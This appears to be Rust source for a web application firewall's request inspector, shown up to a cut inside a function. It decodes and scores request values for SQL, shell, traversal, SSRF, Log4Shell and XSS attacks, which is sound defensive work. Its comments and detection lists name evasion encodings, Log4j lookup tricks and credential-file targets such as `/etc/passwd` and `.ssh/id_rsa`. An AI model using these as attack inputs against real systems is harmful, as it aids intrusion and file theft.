//! Walks a request (path, query, headers, cookies, body) and scores every value.

use std::borrow::Cow;
use std::cell::{Cell, RefCell};
use std::collections::hash_map::RandomState;
use std::collections::{BTreeMap, HashSet};
use std::hash::BuildHasher;
use std::time::{Duration, Instant};

use regex::{Regex, RegexSet, RegexSetBuilder};

use crate::body;
use crate::crlf::Crlf;
use crate::decode::{
    base64_variants, canonical_path, decode, decode_keep_case, fold_html_lookalikes,
    fold_path_lookalikes, percent_decode, stripped_climb, utf7_decode,
};
use crate::exclusion::Exclusion;
use crate::indicators::AttackClass::{self, *};
use crate::indicators::indicators;
use crate::java_serial::{Streams, Verdict};
use crate::ldap::Ldap;
use crate::lexicon::Lexicons;
use crate::markup;
use crate::multipart;
use crate::scanner::Scanners;
use crate::shell::Shell;
use crate::sql::Sql;
use crate::ssrf::Ssrf;

/// Values inspected per request at most (JSON strings inspected clean once are not
/// counted again). Past this the request gets an
/// `inspection_limit` finding (7), so padding can't push a payload past an uninspected
/// limit, and an attacker can't buy unbounded work with one request.
const MAX_VALUES: usize = 8192;

/// Values longer than this are inspected in overlapping windows of this size (up to
/// `Inspector::max_value_len`): decoding and the analysers stay as fast per byte as on
/// short values, and a payload behind padding is still inspected.
const WINDOW: usize = 8 * 1024;

/// Bytes neighbouring windows share at least, so a payload of up to this many bytes that
/// straddles a window boundary is whole in the next window.
const OVERLAP: usize = 1024;

/// How much further back a window may start so that it starts at a word: neighbouring
/// windows share between `OVERLAP` and about `OVERLAP + WORD_SLACK` bytes.
const WORD_SLACK: usize = 256;

/// Time a request may spend in the combined indicator automaton before its remaining
/// values are matched one regex at a time (see [`Inspector::indicator_matches`]).
const SET_BUDGET: Duration = Duration::from_millis(2);

/// JSON nested deeper than this is not walked; the request gets a `json_too_deep`
/// finding (7) instead of being skipped silently.
const MAX_JSON_DEPTH: usize = 64;

/// Input caps for one request. [`Inspector::inspect`] takes them from the inspector's
/// fields; [`Inspector::inspect_with`] takes them from the caller, so one inspector (which
/// is expensive to build) can serve callers whose caps differ or change at run time.
///
/// Start from [`InspectLimits::default`] and change what differs, with the `with_*`
/// methods or by assigning a field: more caps may be added.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub struct InspectLimits {
    /// See [`Inspector::max_value_len`].
    pub max_value_len: usize,
    /// See [`Inspector::max_body_len`].
    pub max_body_len: usize,
    /// See [`Inspector::max_file_len`].
    pub max_file_len: usize,
    /// See [`Inspector::flag_oversize`].
    pub flag_oversize: bool,
    /// Paranoia level, 1 (default) to 4: from 2, the strict indicators count too (what
    /// CRS flags at its default level but real users also send: `$a(1)`, `~+`, `${x}`,
    /// `onabc=`, bare SQL function calls, a command line as a whole value).
    pub paranoia: u8,
}

impl Default for InspectLimits {
    fn default() -> Self {
        Self {
            max_value_len: 64 * 1024,
            max_body_len: 64 * 1024,
            max_file_len: 64 * 1024,
            flag_oversize: true,
            paranoia: 1,
        }
    }
}

impl InspectLimits {
    /// These limits with `max_value_len` = `n`.
    #[must_use]
    pub fn with_max_value_len(mut self, n: usize) -> Self {
        self.max_value_len = n;
        self
    }

    /// These limits with `max_body_len` = `n`.
    #[must_use]
    pub fn with_max_body_len(mut self, n: usize) -> Self {
        self.max_body_len = n;
        self
    }

    /// These limits with `max_file_len` = `n`.
    #[must_use]
    pub fn with_max_file_len(mut self, n: usize) -> Self {
        self.max_file_len = n;
        self
    }

    /// These limits with `flag_oversize` = `on`.
    #[must_use]
    pub fn with_flag_oversize(mut self, on: bool) -> Self {
        self.flag_oversize = on;
        self
    }

    /// These limits at paranoia level `level` (clamped to 1–4).
    #[must_use]
    pub fn with_paranoia(mut self, level: u8) -> Self {
        self.paranoia = level.clamp(1, 4);
        self
    }
}

/// Why a body was not inspected whole (the `inspection_limit` finding's sample).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BodyLimit {
    /// A body of parameters longer than `max_body_len`.
    Body,
    /// Multipart fields, part names and file names longer than `max_body_len` together.
    Fields,
    /// More multipart fields or parts than the parser reads.
    Parts,
    /// A multipart part's header block longer than the parser reads.
    PartHeaders,
}

/// A caller's closure that sees every inspected value (see [`Inspector::inspect_observed`]).
type Observer<'o> = RefCell<&'o mut dyn FnMut(&ValueView<'_>)>;

/// Per-request inspection state.
#[derive(Default)]
struct Scan<'o> {
    limits: InspectLimits,
    /// Indicators left out at some locations ([`Inspector::inspect_excluding`]), and
    /// which of them left something out.
    exclusions: &'o [&'o Exclusion],
    exclusions_used: RefCell<Vec<bool>>,
    observer: Option<Observer<'o>>,
    values: Cell<usize>,
    set_time: Cell<Duration>,
    limited: Cell<bool>,
    too_deep: Cell<bool>,
    /// The body was not inspected whole.
    oversize_body: Cell<Option<BodyLimit>>,
    /// Location of the first value longer than `max_value_len`: the rest of it was not
    /// inspected.
    oversize_value: RefCell<Option<String>>,
    /// The text being inspected may be up to this many times longer than the bytes it was
    /// decoded from (invalid UTF-8 becomes U+FFFD, 3 bytes; UTF-16 CJK text grows by
    /// half): `max_value_len` applies to the bytes received, not to their decoded text.
    expansion: Cell<usize>,
    /// Inspecting a text file upload's content: files may hold NUL bytes, fields can't.
    in_file: Cell<bool>,
    /// Bytes of text file uploads inspected so far. They share a budget of
    /// `max_file_len`, so a body of many large text files costs no more than one file.
    file_bytes: Cell<usize>,
    /// Keyed hashes of JSON strings and XML values already inspected clean in this
    /// request: bulk JSON and XML repeat their keys (and many values) thousands of times,
    /// and a JSON string's result doesn't depend on where it appears, so each is inspected
    /// once (an XML value once per attribute or element name, which is its location). The
    /// hash key is random per process, so a collision can't be forged to skip a payload.
    clean_values: RefCell<HashSet<u64>>,
}

impl Scan<'_> {
    fn new(limits: InspectLimits) -> Self {
        Self {
            limits,
            expansion: Cell::new(1),
            ..Self::default()
        }
    }

    /// Whether an exclusion leaves out `indicator` (of `class`) at `location` (and
    /// notes which).
    fn excluded(&self, location: &str, indicator: &str, class: AttackClass) -> bool {
        let Some(i) = (self.exclusions.iter()).position(|e| e.excludes(location, indicator, class))
        else {
            return false;
        };
        let mut used = self.exclusions_used.borrow_mut();
        if used.len() < self.exclusions.len() {
            used.resize(self.exclusions.len(), false);
        }
        used[i] = true;
        true
    }

    fn body_limit(&self, why: BodyLimit) {
        if self.oversize_body.get().is_none() {
            self.oversize_body.set(Some(why));
        }
    }
}

/// Indicators that are ignored in the URL path.
const PATH_EXEMPT: &[&str] = &["dom_sink", "js_cookie_domain", "generic_event_handler"];

/// Locations that carry URLs or addresses of the client itself, often internal ones
/// (`http://localhost:3000` in development, `10.0.0.7` behind a proxy): no SSRF or
/// remote-file-inclusion analysis there.
const NO_URL_ANALYSIS: &[&str] = &[
    "path",
    "header:referer",
    "header:origin",
    "header:x-forwarded-for",
    "header:x-real-ip",
    "header:true-client-ip",
    "header:x-client-ip",
    "header:forwarded",
];

/// One suspicious value.
#[derive(Debug, Clone)]
pub struct Finding {
    pub class: AttackClass,
    /// 0–10.
    pub score: f64,
    /// Where it was found: `path`, `query:id`, `body:comment`, `json.user.name`, `header:user-agent`, `cookie:sid`.
    pub location: String,
    pub indicators: Vec<&'static str>,
    /// Decoded value for the log, cut to [`SAMPLE_BYTES`].
    pub sample: String,
}

/// One value as the inspector saw it, for callers that compare values across requests
/// (the gateway's near-duplicate detection). See [`Inspector::inspect_observed`].
#[derive(Debug)]
pub struct ValueView<'a> {
    /// As in [`Finding::location`].
    pub location: &'a str,
    /// The decoded value the indicators ran on: URL, `%u`, entity and escape decoding,
    /// lower-cased, whitespace collapsed; at most `max_value_len` bytes.
    pub normalised: &'a str,
    /// The strongest class and its score (0–10), before `min_score` is applied; `None`
    /// when no indicator matched.
    pub top: Option<(AttackClass, f64)>,
}

#[derive(Debug, Clone, Default)]
pub struct Inspection {
    pub findings: Vec<Finding>,
    /// Indexes of the exclusions ([`Inspector::inspect_excluding`]) that left something
    /// out, in order.
    pub excluded: Vec<usize>,
}

impl Inspection {
    pub fn max_score(&self) -> f64 {
        self.findings.iter().map(|f| f.score).fold(0.0, f64::max)
    }

    pub fn top(&self) -> Option<&Finding> {
        self.findings
            .iter()
            .max_by(|a, b| a.score.total_cmp(&b.score))
    }
}

/// What the inspector needs from a request.
pub struct HttpRequest<'a> {
    pub path_and_query: &'a str,
    pub headers: &'a [(String, String)],
    pub content_type: Option<&'a str>,
    pub body: &'a [u8],
}

pub struct Inspector {
    hasher: RandomState,
    set: RegexSet,
    /// The same indicators one by one, for random-looking input (see `indicator_matches`).
    each: Vec<Regex>,
    meta: Vec<(AttackClass, &'static str, f64)>,
    /// The paranoia level from which each indicator counts.
    paranoia: Vec<u8>,
    jndi_only: Vec<bool>,
    comments: Regex,
    lookups: Regex,
    ua_locale: Regex,
    session_names: Regex,
    lexicons: Lexicons,
    shell: Shell,
    sql: Sql,
    ssrf: Ssrf,
    crlf: Crlf,
    ldap: Ldap,
    scanners: Scanners,
    /// Findings below this score are dropped.
    pub min_score: f64,
    /// Longest value inspected, in bytes as received (invalid UTF-8 or UTF-16 that
    /// decodes to longer text doesn't count twice). Values longer than 8 KiB are inspected
    /// in overlapping windows up to this length; the rest of a longer value is not
    /// inspected, and the request gets an `inspection_limit` finding at the value's
    /// location (see `flag_oversize`). Text file uploads are inspected up to this length
    /// without that finding.
    pub max_value_len: usize,
    /// Body bytes of parameters inspected. A body that is not multipart is read up to
    /// this size to tell parameters from a file. If it is parameters (a form, JSON or XML
    /// document, or any body whose content reads as JSON or a form: applications parse
    /// those whatever the declared type), it is inspected up to this size, and a longer one
    /// gets an `inspection_limit` finding (see `flag_oversize`); if it is a file (binary
    /// content, plain text, CSV), it is inspected up to `max_file_len` instead, not
    /// flagged, and binary content is searched whole for server code.
    /// A multipart body is parsed whole: fields, part names and file names are inspected
    /// until together they reach this size (past it, `inspection_limit`), text files until
    /// they reach `max_file_len`, and every binary file is checked for server code.
    pub max_body_len: usize,
    /// Text file content inspected per request, in bytes as received: a body that is a
    /// file (see `max_body_len`), or a multipart body's text files together, each at most
    /// `max_value_len`. The rest is not inspected and not flagged (files are stored, not
    /// parsed as parameters, and uploads are often large); binary files are searched whole
    /// for server code whatever this is. A budget of its own: file content doesn't count
    /// against `max_body_len`.
    pub max_file_len: usize,
    /// Report input that was not inspected because of `max_value_len`, `max_body_len` or
    /// a multipart cap as an `inspection_limit` finding (score 7). Without it, padding a
    /// value or a body past a limit hides a payload behind it.
    pub flag_oversize: bool,
}

impl Default for Inspector {
    fn default() -> Self {
        Self::new()
    }
}

impl Inspector {
    pub fn new() -> Self {
        let ind = indicators();
        let limits = InspectLimits::default();
        // The set holds every indicator. With the default 2 MiB lazy-DFA cache it
        // thrashes and the regex crate falls back to its PikeVM, ~60x slower
        // (1.4 ms instead of ~20 µs per request). 16 MiB per thread leaves headroom
        // for the extra states that varied attack traffic creates.
        let set = RegexSetBuilder::new(ind.iter().map(|i| format!("(?s){}", i.pattern)))
            .dfa_size_limit(16 << 20)
            .build()
            .expect("WAF patterns compile");
        Self {
            hasher: RandomState::new(),
            set,
            each: ind
                .iter()
                .map(|i| Regex::new(&format!("(?s){}", i.pattern)).expect("WAF patterns compile"))
                .collect(),
            meta: ind.iter().map(|i| (i.class, i.name, i.weight)).collect(),
            paranoia: ind.iter().map(|i| i.paranoia).collect(),
            // safe in any header: no header value legitimately holds them (and a CGI
            // program gets every header as an environment variable, for Shellshock)
            jndi_only: ind
                .iter()
                .map(|i| {
                    matches!(i.class, JndiInjection | JavaInjection)
                        || i.name == "shellshock_function"
                })
                .collect(),
            lexicons: Lexicons::new(),
            shell: Shell::new(),
            sql: Sql::new(),
            ssrf: Ssrf::new(),
            crlf: Crlf::new(),
            ldap: Ldap::new(),
            scanners: Scanners::new(),
            comments: Regex::new(r"(?s)/\*.*?\*/").unwrap(),
            // a language tag alone in a User-Agent comment: `(Linux; U; Android 4.4.2; id; …)`
            // (never after `$`: `$(id)` is command substitution)
            ua_locale: Regex::new(r"(?i)(^|[^$])([(;]\s*)[a-z]{2}(?:[-_][a-z]{2,4})?(\s*[;)])")
                .unwrap(),
            // session-id parameter names of common frameworks (CRS 943110 / 943120)
            session_names: Regex::new(
                r"^(jsessionid|jservsession|jwsession|aspsessionid|asp\.net_sessionid|zend_session_id|phpsessid|phpsession|play_session|weblogicsession|wlsession|rack\.session|laravel_session|next-auth\.session-token|meteor_login_token|session[-_]?id|sails\.sid|shiny-token|_session_id|_flask_session|_rails_session|cfid|cfsid|cftoken|connect\.sid|cakephp|ci_session|koa[.:]sess)$",
            )
            .unwrap(),
            // Log4j lookup obfuscation: ${lower:j} ${upper:j} ${::-j} ${env:X:-j} → j
            lookups: Regex::new(r"\$\{\s*(?:lower|upper|::-|[a-z]*:[^:}$]*:-)\s*:?([^}$]*)\}")
                .unwrap(),
            min_score: 3.0,
            max_value_len: limits.max_value_len,
            max_body_len: limits.max_body_len,
            max_file_len: limits.max_file_len,
            flag_oversize: limits.flag_oversize,
        }
    }

    /// The input caps [`Inspector::inspect`] uses: `max_value_len`, `max_body_len`,
    /// `max_file_len` and `flag_oversize`, at paranoia level 1.
    pub fn limits(&self) -> InspectLimits {
        InspectLimits {
            max_value_len: self.max_value_len,
            max_body_len: self.max_body_len,
            max_file_len: self.max_file_len,
            flag_oversize: self.flag_oversize,
            paranoia: 1,
        }
    }

    /// Scores one value. `form` = `+` means space (query strings, form bodies).
    /// Returns the strongest finding, if any reaches `min_score`.
    /// A value longer than `max_value_len` without a stronger finding gives the
    /// `inspection_limit` finding (when `flag_oversize` is on).
    pub fn inspect_value(&self, location: &str, raw: &str, form: bool) -> Option<Finding> {
        self.inspect_value_with(location, raw, form, self.limits())
    }

    /// [`inspect_value`](Self::inspect_value) within `limits` (another paranoia level).
    pub fn inspect_value_with(
        &self,
        location: &str,
        raw: &str,
        form: bool,
        limits: InspectLimits,
    ) -> Option<Finding> {
        let scan = Scan::new(limits);
        let found = self.inspect_value_filtered(&scan, location, raw, form, false);
        if !self.flag_oversize || scan.oversize_value.borrow().is_none() {
            return found;
        }
        let limit = Finding {
            class: ProtocolViolation,
            score: 7.0,
            location: location.to_string(),
            indicators: vec!["inspection_limit"],
            sample: format!("value longer than {} bytes", self.max_value_len),
        };
        match found {
            Some(f) if f.score >= limit.score => Some(f),
            _ => Some(limit),
        }
    }

    /// `inspect_value` within one request's budget.
    fn scan_value(&self, scan: &Scan, location: &str, raw: &str, form: bool) -> Option<Finding> {
        self.inspect_value_filtered(scan, location, raw, form, false)
    }

    /// Indexes of the indicators matching `v`. The combined `RegexSet` is fastest on
    /// ordinary text, but on random-looking input (many distinct characters, little
    /// repetition) its lazy DFA keeps building new states and falls back to a slow engine:
    /// ~8 ms for 8 KiB of random punctuation instead of ~20 µs for prose. One regex at a
    /// time stays under ~0.4 ms there. Both give the same matches; only the speed differs.
    fn indicator_matches(&self, v: &str, per_regex: bool, jndi_only: bool) -> Vec<usize> {
        if per_regex {
            self.each
                .iter()
                .enumerate()
                .filter(|(i, r)| (!jndi_only || self.jndi_only[*i]) && r.is_match(v))
                .map(|(i, _)| i)
                .collect()
        } else {
            self.set.matches(v).into_iter().collect()
        }
    }

    /// Scores a value up to `max_value_len`, in overlapping windows when it is long, and
    /// returns the strongest finding. A longer value marks the request as oversize.
    fn inspect_value_filtered(
        &self,
        scan: &Scan,
        location: &str,
        raw: &str,
        form: bool,
        jndi_only: bool,
    ) -> Option<Finding> {
        let max = scan
            .limits
            .max_value_len
            .saturating_mul(scan.expansion.get().max(1));
        let inspected = truncate(raw, max);
        if inspected.len() < raw.len() && scan.oversize_value.borrow().is_none() {
            *scan.oversize_value.borrow_mut() = Some(location.to_string());
        }
        // Java serialized objects are read whole, once, whichever window shows a signature
        let java = Streams::new(inspected, form);
        windows(inspected)
            .into_iter()
            .filter_map(|w| self.score_window(scan, location, w, form, jndi_only, &java))
            .max_by(|a, b| a.score.total_cmp(&b.score))
    }

    /// Text file content: inspected up to `max_value_len`, while the request's text files
    /// stay within `max_file_len` together. A longer file, or one past that budget, is not
    /// oversize (files are stored, not parsed as parameters, and uploads are often large),
    /// and only its head is copied.
    fn scan_file_text(&self, scan: &Scan, location: &str, content: &[u8]) -> Option<Finding> {
        let used = scan.file_bytes.get();
        let room = scan.limits.max_file_len.saturating_sub(used);
        let head = &content[..content.len().min(scan.limits.max_value_len).min(room)];
        if head.is_empty() {
            return None;
        }
        scan.file_bytes.set(used + head.len());
        let text = String::from_utf8_lossy(head);
        // a cut through a character, or invalid bytes, may make the text a little longer
        let text = truncate(&text, scan.limits.max_value_len);
        scan.in_file.set(true);
        let found = self.scan_value(scan, location, text, false);
        scan.in_file.set(false);
        found
    }

    /// Scores one value of at most about `WINDOW` bytes (of the whole value `java` reads);
    /// each counts against the request's value budget.
    fn score_window(
        &self,
        scan: &Scan,
        location: &str,
        raw: &str,
        form: bool,
        jndi_only: bool,
        java: &Streams,
    ) -> Option<Finding> {
        if raw.is_empty() {
            return None;
        }
        let n = scan.values.get();
        if n >= MAX_VALUES {
            scan.limited.set(true);
            return None;
        }
        scan.values.set(n + 1);
        // User-Agent locale tokens: `; id;` is Indonesian in UC Browser and BlackBerry
        // agents, not a chained `id` command
        let ua_cleaned;
        let raw = if location == "header:user-agent" {
            ua_cleaned = self.ua_locale.replace_all(raw, "$1$2$3");
            ua_cleaned.as_ref()
        } else {
            raw
        };
        let decoded = decode(raw, form);
        let mut scores: BTreeMap<AttackClass, (f64, Vec<&'static str>)> = BTreeMap::new();
        let excluding = !scan.exclusions.is_empty();
        let mut add = |class, name, w| {
            if excluding && scan.excluded(location, name, class) {
                return;
            }
            let e = scores.entry(class).or_insert((0.0, Vec::new()));
            if !e.1.contains(&name) {
                e.0 += w;
                e.1.push(name);
            }
        };

        let mut resolved = decoded.clone();
        for _ in 0..3 {
            let next = self.lookups.replace_all(&resolved, "$1").into_owned();
            if next == resolved {
                break;
            }
            resolved = next;
        }
        let mut variants = vec![
            self.comments.replace_all(&decoded, "").into_owned(),
            self.comments.replace_all(&decoded, " ").into_owned(),
            resolved,
            decoded.clone(),
        ];
        // the value's own decodings (not base64, UTF-7 or look-alike folds of it)
        let n_basic = variants.len();
        // Payloads hidden in base64 (whole values or fragments).
        let kept_case = decode_keep_case(raw, form);
        // UTF-7 (`+ADw-script+AD4-`)
        if let Some(u7) = utf7_decode(&kept_case) {
            variants.push(decode(&u7, false));
        }
        // look-alike brackets and quotes folded to HTML syntax (`＜script＞`, `¼script¾`)
        if let Some(folded) = fold_html_lookalikes(&decoded) {
            variants.push(folded);
        }
        // look-alike dots and slashes and `0x2e`-style hex folded to a path (`．．∕`)
        if let Some(folded) = fold_path_lookalikes(&decoded) {
            variants.push(folded);
        }
        // browsers drop tabs and newlines inside URL schemes (`ja&tab;vascript:`)
        let squeezed: String = kept_case
            .chars()
            .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
            .collect::<String>()
            .to_lowercase();
        let split_scheme = ["javascript:", "vbscript:"]
            .iter()
            .any(|s| squeezed.contains(s) && !decoded.contains(s));
        if split_scheme {
            add(CrossSiteScripting, "js_uri_split", 7.0);
        }
        let n_plain = variants.len();
        variants.extend(base64_variants(&kept_case));
        // HTML and script documents in base64 `data:` URIs (`data:text/html;base64,…`)
        variants.extend(markup::data_uri_documents(&kept_case));
        let per_regex = scan.set_time.get() >= SET_BUDGET || variants.iter().any(|v| diverse(v));
        let started = (!per_regex).then(Instant::now);
        for (vi, v) in variants.iter().enumerate() {
            // identical variants (no comments, no lookups: the usual case) are scanned once
            if variants[..vi].contains(v) {
                continue;
            }
            let mut read_markup = None;
            for idx in self.indicator_matches(v, per_regex, jndi_only) {
                if jndi_only && !self.jndi_only[idx] {
                    continue;
                }
                if self.paranoia[idx] > scan.limits.paranoia {
                    continue;
                }
                let (class, name, w) = self.meta[idx];
                // JS property names and `onx=` alone in a URL path are page names
                // (`/javascript-manual/document.cookie`), not code
                if location == "path" && PATH_EXEMPT.contains(&name) {
                    continue;
                }
                // the client's own address or origin (`Origin: http://localhost:3000`):
                // URL indicators don't apply there
                if matches!(class, Ssrf | RemoteFileInclusion)
                    && location.starts_with("header:")
                    && NO_URL_ANALYSIS.contains(&location)
                {
                    continue;
                }
                // a Markdown table row (`| id | name |`): cells between pipes, not a
                // pipeline into `id`
                if name == "shell_chain" && is_table_row(v) {
                    continue;
                }
                // `javascript:void(0)`, the link of countless buttons that analytics record
                // as the clicked link: a script URI that runs nothing calls nothing
                if name == "js_uri_call" && inert_script_uris(v) {
                    continue;
                }
                // an SVG of shapes alone (`data:image/svg+xml,<svg …><path d="…"/></svg>`,
                // a button's icon in a click tracker's record) runs and loads nothing, no
                // more than a `<div>` does
                if name == "dangerous_tag" && inert_svg_drawing(v) {
                    continue;
                }
                // `<p><img src="a.png"><br>`, a rich-text body: in a request body (JSON,
                // form, multipart, XML), a quote that ends an attribute of the value's own
                // tag breaks out of nothing; only one in text, outside every tag, does
                // (`"><svg …`). URLs, cookies and headers carry no rich text, and there
                // any quote before `>` and a tag still counts.
                if matches!(name, "html_breakout" | "attribute_breakout_handler")
                    && (location.starts_with("body") || location.starts_with("json"))
                {
                    let m = read_markup.get_or_insert_with(|| markup::read(v));
                    let breakout = if name == "html_breakout" {
                        markup::tag_breakout(v, m)
                    } else {
                        markup::attribute_breakout(v, m)
                    };
                    if !breakout {
                        continue;
                    }
                }
                // `query q($where: Filter) { items(where: $where) }`: a GraphQL variable
                // that happens to be called `where`, not Mongo's `$where` key
                if name == "mongo_where" && graphql_where_variables(v) {
                    continue;
                }
                // A Java serialized object (`rO0AB…`) is scored by the classes it names:
                // an application's own objects pass, a gadget chain's classes block, and a
                // stream that can't be read whole keeps the signature's weight. At paranoia
                // 2, and for a signature only a further decoding shows, any object does.
                if name == "java_serialized_object" && vi < n_basic && scan.limits.paranoia < 2 {
                    match java.verdict() {
                        Verdict::Ordinary => continue,
                        Verdict::Gadget => {
                            add(JavaInjection, "java_serialized_gadget", 9.0);
                            continue;
                        }
                        Verdict::Unreadable => {}
                    }
                }
                add(class, name, w);
                // a header never holds shell command substitution legitimately
                // (Shellshock-era payloads in User-Agent, Referer, X-Forwarded-For)
                if name.starts_with("backtick_command") && location.starts_with("header:") {
                    add(CommandInjection, "header_command_substitution", 4.0);
                }
            }
            // tags and attributes as a browser's tokenizer reads them
            if !jndi_only && v.contains('<') {
                let m = read_markup.get_or_insert_with(|| markup::read(v));
                for (name, w) in markup::indicators(v, m) {
                    add(CrossSiteScripting, name, w);
                }
            }
        }
        if let Some(t) = started {
            scan.set_time.set(scan.set_time.get() + t.elapsed());
        }
        // Word lists: decoded value, comment-stripped value and base64 decodings.
        let mut lexicon_inputs: Vec<&String> = vec![&decoded, &variants[0]];
        lexicon_inputs.extend(variants.iter().skip(n_plain));
        for v in lexicon_inputs {
            for (class, name, w) in self.lexicons.scan(location, v) {
                // other headers: only header-safe classes (Log4Shell, Java)
                if !jndi_only || class == JavaInjection {
                    add(class, name, w);
                    // the whole value is the path of an OS file (`/etc/passwd`,
                    // `.ssh/id_rsa`, `c:\boot.ini`): a file-read attempt. In prose the same
                    // path comes with words around it and stays at the list's weight. (Not
                    // the URL path: that is always a path.)
                    if name == "lfi_os_file" && location != "path" && path_value(v) {
                        add(PathTraversal, "lfi_path_value", 4.0);
                    }
                }
            }
        }
        if !jndi_only {
            // SQL structure: string / numeric breakout, whole-value expressions,
            // database functions.
            let strict = scan.limits.paranoia >= 2;
            // paranoia 2: any call of a function of the CRS PHP list
            if strict
                && self
                    .lexicons
                    .scan(location, &decoded)
                    .iter()
                    .any(|(_, n, _)| *n == "php_function_call")
            {
                add(PhpInjection, "php_function_call_strict", 2.0);
            }
            for (name, w) in self.sql.scan(&decoded) {
                add(SqlInjection, name, w);
                // paranoia 2: any database function call (`coalesce(`, `find_in_set(`)
                if strict && name == "sql_known_function" {
                    add(SqlInjection, "sql_function_call_strict", 4.0);
                }
            }
            // Shell commands: newlines kept, they separate commands.
            if location != "path" {
                let found = self.shell.scan(&kept_case.to_lowercase());
                // paranoia 2: a whole value that is a command line (`gunzip -c /var/x`)
                let line = strict
                    && found.iter().any(|(n, _)| *n == "shell_command_word")
                    && found.iter().any(|(n, _)| *n == "shell_command_args");
                for (name, w) in found {
                    add(CommandInjection, name, w);
                }
                if line {
                    add(CommandInjection, "shell_command_line_strict", 1.0);
                }
            }
            // Line breaks that start protocol lines: response splitting, mail commands
            // (base64 decodings keep their line breaks).
            let decodings = variants[n_plain..].iter().map(|v| (v.as_str(), true));
            for (v, base64) in std::iter::once((kept_case.as_str(), false)).chain(decodings) {
                for (class, name, w) in self.crlf.scan(location, v, base64) {
                    add(class, name, w);
                }
            }
            // a security scanner that names itself (sqlmap, Nuclei, OpenVAS, ffuf)
            if location == "header:user-agent" && self.scanners.is_scanner(&decoded) {
                add(Scanner, "scanner_user_agent", 7.0);
            }
            // LDAP filter syntax, also in base64 decodings (not in headers: a user agent
            // is parentheses, and no header value is put into a directory search)
            if !location.starts_with("header:") {
                for v in std::iter::once(&decoded).chain(&variants[n_plain..]) {
                    for (name, w) in self.ldap.scan(v) {
                        add(LdapInjection, name, w);
                    }
                }
            }
            // URLs and host names: SSRF targets and remote file inclusion.
            // (the Referer is set by browsers; `http://localhost` there is development)
            if !NO_URL_ANALYSIS.contains(&location) {
                let param = location
                    .split_once(':')
                    .map(|(_, n)| n.rsplit('.').next().unwrap_or(n));
                for (name, w) in self.ssrf.scan(&decoded, param, strict) {
                    let class = if name.starts_with("rfi_") {
                        RemoteFileInclusion
                    } else {
                        Ssrf
                    };
                    add(class, name, w);
                }
            }
            // Binary upload bodies and files legitimately contain NUL bytes; parameters
            // never should, unless the NUL is part of binary data (control characters
            // before it: no path to cut short). A JSON string carries binary data and
            // bot-manager sensor strings as text, so there a NUL counts where it cuts a
            // file name short.
            if location != "body"
                && !scan.in_file.get()
                && (decoded.contains('\0') || raw.to_ascii_lowercase().contains("%00"))
                && !nul_in_binary(&decoded)
                && (!location.starts_with("json") || nul_ends_a_path(&decoded))
            {
                add(PathTraversal, "null_byte", 7.0);
            }
            // The path a file API opens for the value (`\` read as `/`, Tomcat's `..;/` as
            // `../`, `/etc//passwd` and `/./etc/./passwd` as `/etc/passwd`, full-width
            // letters folded), and the path a filter that strips `../` once leaves
            // (`....//` and `..././` become `../`): the traversal indicators and the OS-file
            // lists read those too. Only them: the folding means nothing to other classes.
            let canonical = canonical_path(&decoded);
            let stripped = stripped_climb(&decoded);
            for form in canonical.iter().chain(&stripped) {
                // the traversal indicators one by one (a handful: cheaper than the whole
                // set); the look-alike variant may be this form, scanned already
                if !variants.contains(form) {
                    for (idx, &(class, name, w)) in self.meta.iter().enumerate() {
                        if class == PathTraversal
                            && self.paranoia[idx] <= scan.limits.paranoia
                            && self.each[idx].is_match(form)
                        {
                            add(class, name, w);
                        }
                    }
                }
                for (class, name, w) in self.lexicons.scan_class(location, form, PathTraversal) {
                    add(class, name, w);
                    if name == "lfi_os_file" && location != "path" && path_value(form) {
                        add(PathTraversal, "lfi_path_value", 4.0);
                    }
                }
            }
            // a climb that only appears once a filter has stripped `../` was built to pass
            // that filter
            if stripped.is_some() {
                add(PathTraversal, "stripped_traversal", 5.0);
            }
            let lower_raw = raw.to_ascii_lowercase();
            // A traversal that only appears once the dots are decoded (`%2e`, double
            // encoding, overlong UTF-8, `%u` or look-alike characters, `0x2e`, entities) or
            // once a path parameter is dropped (`..;/`) was disguised on purpose: browsers
            // and HTTP libraries never encode `.`, only `/` and `\` (`..%2F`, which is why
            // that alone stays weak), and write no `..;/`. Base64 decodings are left out:
            // random tokens can contain `../` by chance.
            let plain = lower_raw.replace("%2f", "/").replace("%5c", "\\");
            let plain_traversal = plain.contains("../") || plain.contains("..\\");
            let decoded_traversal = variants[..n_plain]
                .iter()
                .chain(&canonical)
                .any(|v| v.contains("../") || v.contains("..\\"));
            if decoded_traversal && !plain_traversal {
                add(PathTraversal, "disguised_traversal", 5.0);
            } else if [
                "%2e%2e", "%252e", "..%2f", "..%5c", "%c0%ae", "%c0%af", ".%2e", "%2e.",
            ]
            .iter()
            .any(|p| lower_raw.contains(p))
            {
                add(PathTraversal, "encoded_traversal", 3.0);
            }
            if decoded.contains("/*!") {
                add(SqlInjection, "versioned_comment", 4.0);
            } else if decoded.contains("/*") && decoded.contains("*/") {
                add(SqlInjection, "inline_comment", 2.0);
            }
        }

        let top = scores.into_iter().max_by(|a, b| a.1.0.total_cmp(&b.1.0));
        if let Some(observe) = &scan.observer {
            (observe.borrow_mut())(&ValueView {
                location,
                normalised: &decoded,
                top: top.as_ref().map(|(c, (s, _))| (*c, s.min(10.0))),
            });
        }
        let (class, (score, inds)) = top?;
        let score = score.min(10.0);
        if score < self.min_score {
            return None;
        }
        Some(Finding {
            class,
            score,
            location: location.to_string(),
            indicators: inds,
            sample: truncate(&decoded, SAMPLE_BYTES).to_string(),
        })
    }

    /// Inspects path, query parameters, cookies, user agent, referer, other headers
    /// (Log4Shell lookups only) and the body (form, JSON, XML, text, multipart), within
    /// the inspector's own [`limits`](Self::limits).
    pub fn inspect(&self, req: &HttpRequest) -> Inspection {
        self.inspect_with(req, self.limits())
    }

    /// [`inspect`](Self::inspect) within `limits` instead of the inspector's own fields.
    pub fn inspect_with(&self, req: &HttpRequest, limits: InspectLimits) -> Inspection {
        self.inspect_scan(req, Scan::new(limits))
    }

    /// [`inspect_with`](Self::inspect_with), calling `observe` once for every value it
    /// inspects, whatever its score (a JSON key or string already inspected clean in this
    /// request is not repeated). Synthetic findings (`inspection_limit`, `json_too_deep`,
    /// multipart anomalies, upload checks) are not values and are not observed.
    pub fn inspect_observed(
        &self,
        req: &HttpRequest,
        limits: InspectLimits,
        observe: &mut dyn FnMut(&ValueView<'_>),
    ) -> Inspection {
